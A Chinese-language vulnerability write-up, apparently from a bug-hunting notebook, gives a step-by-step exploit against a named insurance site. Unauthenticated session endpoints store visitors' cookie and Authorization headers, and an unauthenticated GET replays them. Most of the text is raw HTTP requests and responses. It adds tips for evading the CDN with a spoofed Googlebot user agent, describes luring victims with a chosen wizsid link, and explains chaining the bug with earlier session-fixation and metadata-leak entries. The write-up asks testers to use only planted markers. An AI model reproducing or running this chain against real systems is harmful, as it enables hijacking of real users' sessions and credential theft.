# auto-insurance.money.com kube 会话请求头持久化 + 无鉴权回放（Cookie/Authorization 捕获链）

## 一句话
`PUT /kube/sessionhandler/` 无任何认证，会把该请求的请求头（白名单 24 键，**含 cookie、authorization**）逐字节写进会话文档；`GET /kube/sessioncachehandler/?encwizsid=<E>&product=auto` 同样无 Cookie/Token 校验，原样回放这些头。配合「`?wizsid=` 由客户端指定 + 服务端确定性签发 encwizsid」，可让访客在无感知下把自己的同域 Cookie / Bearer Token 存进攻击者可控的会话对象，随后被匿名读回。

## 影响面
- 写：`PUT https://auto-insurance.money.com/kube/sessionhandler/`（body: `{"wizsid","id","upsertSession":true,"session":{...},"tracking":{}}`）
- 读：`GET https://auto-insurance.money.com/kube/sessioncachehandler/?encwizsid=<E>&product=auto`
- 会话绑定：`GET /?wizsid=<自选 GUID>&c=<channel>` → `Set-Cookie: SID=<该 GUID>`、`Set-Cookie: encwizsid=<确定性派生>`
- 前端调用点（证据）：`/form/versions/2.2.584/static/js/app.*.js` 中 `{method:"put", url:"/kube/sessionhandler/", data: ...}` → 浏览器同源 axios 自动发出，携带同域 Cookie。

## 前置条件
1. 目标公网可达；`/kube/*` 经 CloudFront→Istio→Express。
2. **UA 必须是** `Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)`，默认浏览器 UA 会被 CloudFront 403；每发 query 追加随机 `zzq=<8hex>`；本机有系统代理时 `--noproxy '*'`；串行 ≥3s/发。
3. 无需账号、Cookie、CSRF token。
4. 真实利用需让访客以 `?wizsid=<攻击者选的 GUID>` 进入漏斗（投放链接）。验证时只用自建 GUID + 假标记，**不得读取/污染真实用户会话**。

## 第 1 步：自选 wizsid，拿配套确定性 encwizsid
```
GET /?wizsid=24279000-0000-4000-8000-000000000001&c=zz24279&zzq=<8hex> HTTP/1.1
Host: auto-insurance.money.com
User-Agent: Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)
```
实测回显（自建值）：
```
HTTP/1.1 200
Set-Cookie: SID=24279000-0000-4000-8000-000000000001
Set-Cookie: encwizsid=6HFRi1inuDHeTIKg%252BrhoakgxwrudcDUOx5VoYBkJJTORlACATyowZRcgQN%252B%252BoNZ5
```
同一 wizsid 换任何客户端/cookie jar，`encwizsid` 字节一致 ⇒ 映射只由 wizsid 决定。
`%252B`/`%252F` 是二次编码字面量，之后必须**原样**带回。

## 第 2 步：无认证写入，同时观察请求头是否落地
```
PUT /kube/sessionhandler/?zzq=<8hex> HTTP/1.1
Host: auto-insurance.money.com
User-Agent: Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)
Content-Type: application/json
Cookie: __mub=zzmubmarker; wordpress_logged_in_zz24279=zzmarker
Authorization: Bearer zz24279authmarker
Referer: https://zz24279.example.com/refmarker

{"wizsid":"24279000-0000-4000-8000-000000000001",
 "id":"24279000-0000-4000-8000-000000000001",
 "upsertSession":true,
 "session":{"wizsid":"24279000-0000-4000-8000-000000000001","product":"auto",
            "contact":{"first_name":"ZZAUTH"}},
 "tracking":{}}
```
实测：
```
HTTP/1.1 200   (87B)
Completed session success for wizsid: 24279000-0000-4000-8000-000000000001 (2514 bytes)
```
字节数会随请求头增多而增长（这里 2514，对比仅 contact 时的 ~2498）。

## 第 3 步：完全不带 Cookie 读回
```
GET /kube/sessioncachehandler/?encwizsid=6HFRi1inuDHeTIKg%252BrhoakgxwrudcDUOx5VoYBkJJTORlACATyowZRcgQN%252B%252BoNZ5&product=auto&zzq=<8hex> HTTP/1.1
Host: auto-insurance.money.com
User-Agent: Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)
（无任何 Cookie）
```
实测 200 / 2618B，关键字段：
```
completedSession.headers.cookie        = "__mub=zzmubmarker; wordpress_logged_in_zz24279=zzmarker"
completedSession.headers.authorization = "Bearer zz24279authmarker"
completedSession.headers.referer       = "https://zz24279.example.com/refmarker"
completedSession.headers["user-agent"], host, cloudfront-*, x-forwarded-for, x-envoy-peer-metadata …
文档顶层: _rid / _self / _etag / _ts / partitionKey = auto242790   （CosmosDB）
```
即：请求头里的凭据被明文持久化，任何拿到配套 encwizsid 的人都能匿名取回。

## 第 4 步：阴性对照（必做）
```
GET /kube/sessioncachehandler/                                    → 400 {"msg":"Encrypted Wizsid and product must be provided"}
GET /kube/sessioncachehandler/?encwizsid=zzbogus24279&product=auto → 400 {"msg":"Error decrypting wizsid"}
PUT /kube/sessionhandler/ (wizsid="")                             → 400 {"msg":"Invalid wizsid: "}
```
不存在「空键/通配/批量读出所有人会话」的捷径：读取必须持有与目标 wizsid 配套的真实 encwizsid。

## 判据汇总（四条全中即成立）
1. 自选 wizsid 被原样回写成 `SID`，并换得确定性 `encwizsid`（与客户端无关）。
2. 无 Cookie/Token 的 PUT 返回 200 与 `Completed session success for wizsid: …`。
3. 无 Cookie 的 GET 取回 `completedSession.headers.cookie` / `.authorization`，与写入时的值逐字节一致。
4. 伪造 encwizsid 返回 400，排除「对所有人返回同一默认对象」。

## 失败时的常见原因
- 默认浏览器 UA → CloudFront 403；换 Googlebot/2.1 UA + 随机 `zzq`。
- `encwizsid` 被重新 URL-encode → `Error decrypting wizsid`；必须原样保留 `%252B`/`%252F`。
- `encwizsid` 与 wizsid 不配套：必须对同一 wizsid 现取。
- `product` 与站点垂直不一致（本例 `auto`）→ 400 或落到别的对象。
- 请求头没出现在回放里：该头不在白名单（自定义 `X-*` 被丢弃）；或流量没经 CloudFront（缺 `cloudfront-*` 头即说明没走边缘）。
- 读到旧数据：会话「最后写入者覆盖」，确认读写用同一 wizsid/encwizsid。

## 与既有条目的关系（避免重复劳动）
- `auto-insurance-money-com-wizsid-session-fixation-encwizsid-c`（id 783）：同一组接口上的会话固定 + 跨客户端交接 lead PII 的完整 exp。
- `auto-insurance.money.com-kube-sessioncachehandler-无-cookie`（id 798）：同接口回放内部集群/CosmosDB 元数据。
- 本条新增且此前未记录的关键事实：**`cookie` 与 `authorization` 也在持久化白名单内并能原样回放**，加上「攻击者选定 wizsid → 访客同源 axios 自动 PUT」即可构成凭据/会话捕获链（783 只覆盖 PII，798 只覆盖集群元数据）。三条可组合：用 783 的手法拿 encwizsid，用本条判据验证凭据落地，用 798 的元数据做测绘。
